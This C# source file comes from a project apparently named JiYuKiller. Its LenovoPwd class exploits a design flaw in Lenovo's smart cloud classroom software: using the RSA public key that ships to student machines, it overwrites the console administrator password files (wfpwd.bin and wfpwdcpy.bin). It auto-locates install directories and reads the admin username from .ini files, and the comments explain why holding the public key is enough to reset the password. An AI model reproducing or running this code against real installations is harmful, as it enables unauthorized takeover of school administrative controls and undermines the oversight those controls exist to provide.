using System.Numerics;
using System.Security.Cryptography;
using System.Text;

namespace JiYuKiller.Core.Crypto;

/// <summary>
/// 联想智能云教室（联想 EDU 云机房 / 智慧云课堂）控制台管理员密码文件读写。
/// 对齐 cjhdevact/LenovoEduCloudPWSet 的 CNG 实现与 _analysis\work-re\port-lenovo-pwd.py（Python/cryptography）：
///   wfpwd.bin = HEX_UPPER( RSA-OAEP-SHA1( wfbspubkey.bin, UTF8(密码明文) ) )
///   - 公钥 wfbspubkey.bin：SPKI DER（RSA 2048，随学生机分发，与服务端同密钥体系）
///   - OAEP：RFC 3447，Hash=SHA-1，MGF1=SHA-1，label 为空 → RSAEncryptionPadding.OaepSHA1
///   - 密文固定 256 字节 → wfpwd.bin 固定 512 个大写 hex 字符（无换行）
///   - wfpwdcpy.bin 为密码副本，若存在须同步覆盖
/// 原理（06 报告 §1）：服务端用私钥解密 wfpwd.bin，因此拿到公钥即可重写管理员密码。
/// </summary>
public static class LenovoPwd
{
    /// <summary>用 SPKI DER 公钥加密 UTF-8 明文，返回大写 hex（512 字符，与 wfpwd.bin 格式一致）。</summary>
    public static string EncryptToHex(byte[] spkiPublicKey, string plainUtf8)
    {
        ArgumentNullException.ThrowIfNull(spkiPublicKey);
        ArgumentNullException.ThrowIfNull(plainUtf8);

        using var rsa = RSA.Create();
        rsa.ImportParameters(ParseSpkiPublicKey(spkiPublicKey));
        byte[] cipher = rsa.Encrypt(Encoding.UTF8.GetBytes(plainUtf8), RSAEncryptionPadding.OaepSHA1);
        return Convert.ToHexString(cipher);
    }

    /// <summary>读控制台目录下的 wfpwd.bin（大写 hex 文本）。不存在返回 ""。</summary>
    public static string ReadCurrent(string consoleDir)
    {
        var path = Path.Combine(consoleDir, "wfpwd.bin");
        return File.Exists(path) ? File.ReadAllText(path) : "";
    }

    /// <summary>
    /// 重置控制台管理员密码：读 consoleDir 下 wfbspubkey.bin（SPKI DER）→ OAEP-SHA1 加密 →
    /// 写 wfpwd.bin（大写 hex，无换行），若存在 wfpwdcpy.bin 也同步覆盖。找不到公钥返回 false。
    /// </summary>
    public static bool ResetPassword(string consoleDir, string newPassword)
    {
        try
        {
            var pubPath = Path.Combine(consoleDir, "wfbspubkey.bin");
            if (!File.Exists(pubPath)) return false;
            string hex = EncryptToHex(ReadSpkiKey(pubPath), newPassword);
            File.WriteAllText(Path.Combine(consoleDir, "wfpwd.bin"), hex);
            var copyPath = Path.Combine(consoleDir, "wfpwdcpy.bin");
            if (File.Exists(copyPath)) File.WriteAllText(copyPath, hex);
            return true;
        }
        catch (Exception ex) when (ex is IOException or UnauthorizedAccessException or CryptographicException or FormatException)
        {
            return false;
        }
    }

    /// <summary>读取公钥文件（SPKI DER 原始字节）。</summary>
    public static byte[] ReadSpkiKey(string path) => File.ReadAllBytes(path);

    /// <summary>常见控制台目录（联想智能云教室客户端）。</summary>
    public static string[] CommonConsoleDirs() => new[]
    {
        @"C:\Program Files (x86)\Lenovo\联想智能云教室客户端",
        @"C:\Program Files\Lenovo\联想智能云教室客户端",
        @"C:\Program Files (x86)\Lenovo\Lenovo Smart Classroom",
        @"C:\Program Files\Lenovo\Lenovo Smart Classroom",
        @"C:\Program Files (x86)\Lenovo",
        @"C:\Program Files\Lenovo",
    };

    /// <summary>自动定位含 wfbspubkey.bin 的目录；找不到返回 null。</summary>
    public static string? FindConsoleDir()
    {
        foreach (var d in CommonConsoleDirs())
        {
            try
            {
                if (File.Exists(Path.Combine(d, "wfbspubkey.bin"))) return d;
                if (Directory.Exists(d))
                {
                    var hit = Directory.GetFiles(d, "wfbspubkey.bin", SearchOption.AllDirectories).FirstOrDefault();
                    if (hit != null) return Path.GetDirectoryName(hit);
                }
            }
            catch { }
        }
        return null;
    }

    /// <summary>
    /// 读管理员用户名：BSSvrCfg.ini 中 MagUserName=（06 报告 §1，明文）。扫目录下 *.ini 全部键值。
    /// 找不到返回 ""。
    /// </summary>
    public static string ReadAdminUserName(string consoleDir)
    {
        try
        {
            foreach (var ini in Directory.GetFiles(consoleDir, "*.ini", SearchOption.AllDirectories))
            {
                foreach (var line in File.ReadAllLines(ini))
                {
                    var t = line.Trim();
                    if (t.StartsWith("MagUserName", StringComparison.OrdinalIgnoreCase))
                    {
                        int eq = t.IndexOf('=');
                        if (eq > 0) return t[(eq + 1)..].Trim().Trim('"');
                    }
                }
            }
        }
        catch { }
        return "";
    }

    /// <summary>
    /// 手写 SPKI DER → RSAParameters：
    /// SubjectPublicKeyInfo ::= SEQUENCE { AlgorithmIdentifier SEQUENCE { OID, NULL }, subjectPublicKey BIT STRING }
    /// subjectPublicKey 内含 RSAPublicKey ::= SEQUENCE { INTEGER n, INTEGER e }。
    /// 模数转大端无符号字节后向上取整到 8 的倍数（左补零，保证 ImportParameters 后密钥位长 = len*8）；
    /// 指数去前导零后原样返回（≤4 字节，CNG 可接受）。
    /// </summary>
    private static RSAParameters ParseSpkiPublicKey(byte[] der)
    {
        int pos = 0;
        var (tag, contentStart, contentLength) = ReadElement(der, ref pos);
        if (tag != 0x30 || contentStart + contentLength != der.Length)
            throw new FormatException("SPKI 根元素不是标准 SEQUENCE");

        // 1) AlgorithmIdentifier（SEQUENCE，跳过）
        int p = contentStart;
        var (algTag, algStart, algLen) = ReadElement(der, ref p);
        if (algTag != 0x30) throw new FormatException("SPKI 缺少 AlgorithmIdentifier");
        p = algStart + algLen;

        // 2) BIT STRING（首字节为未用位数，须为 0，其后是 RSAPublicKey DER）
        var (bsTag, bsStart, bsLen) = ReadElement(der, ref p);
        if (bsTag != 0x03 || bsLen < 1 || der[bsStart] != 0)
            throw new FormatException("SPKI subjectPublicKey 不是 BIT STRING");
        int innerPos = bsStart + 1, innerEnd = bsStart + bsLen;

        // 3) RSAPublicKey ::= SEQUENCE { INTEGER n, INTEGER e }
        var (rsaTag, rsaStart, rsaLen) = ReadElement(der, ref innerPos);
        if (rsaTag != 0x30 || rsaStart + rsaLen != innerEnd)
            throw new FormatException("BIT STRING 内容不是 RSAPublicKey SEQUENCE");
        innerPos = rsaStart; // 进入 RSAPublicKey 内容读 n / e
        var (nTag, nStart, nLen) = ReadElement(der, ref innerPos);
        if (nTag != 0x02) throw new FormatException("模数不是 INTEGER");
        var (eTag, eStart, eLen) = ReadElement(der, ref innerPos);
        if (eTag != 0x02) throw new FormatException("公钥指数不是 INTEGER");
        if (innerPos != innerEnd) throw new FormatException("RSAPublicKey 尾部有多余字节");

        return new RSAParameters
        {
            Modulus = ToUnsignedBigEndian(der, nStart, nLen, padToByteMultiple: true),
            Exponent = ToUnsignedBigEndian(der, eStart, eLen, padToByteMultiple: false),
        };
    }

    /// <summary>读取一个 DER TLV 元素：返回 (tag, 内容起始, 内容长度)，并把 pos 推进到内容末尾。</summary>
    private static (byte Tag, int ContentStart, int Length) ReadElement(byte[] der, ref int pos)
    {
        if (pos >= der.Length) throw new FormatException("DER 数据不足");
        byte tag = der[pos++];
        if (pos >= der.Length) throw new FormatException("DER 缺少长度字节");
        int length = der[pos++];
        if ((length & 0x80) != 0)
        {
            int n = length & 0x7F;
            if (n == 0 || n > 4 || pos + n > der.Length) throw new FormatException("DER 长度非法");
            length = 0;
            for (int i = 0; i < n; i++) length = (length << 8) | der[pos++];
        }
        if (pos + length > der.Length) throw new FormatException("DER 内容越界");
        int start = pos;
        pos = start + length;
        return (tag, start, length);
    }

    /// <summary>
    /// DER INTEGER 内容 → 无符号大端字节数组（BigInteger 转换，自动去符号位前导零）。
    /// padToByteMultiple=true 时长度向上取整到 8 的倍数（左补零）。
    /// </summary>
    private static byte[] ToUnsignedBigEndian(byte[] der, int start, int length, bool padToByteMultiple)
    {
        var magnitude = new BigInteger(der.AsSpan(start, length), isUnsigned: true, isBigEndian: true);
        byte[] raw = magnitude.ToByteArray(isUnsigned: true, isBigEndian: true);
        if (!padToByteMultiple) return raw;
        int outLen = ((raw.Length + 7) / 8) * 8;
        if (outLen == raw.Length) return raw;
        var bytes = new byte[outLen];
        Array.Copy(raw, 0, bytes, outLen - raw.Length, raw.Length);
        return bytes;
    }
}
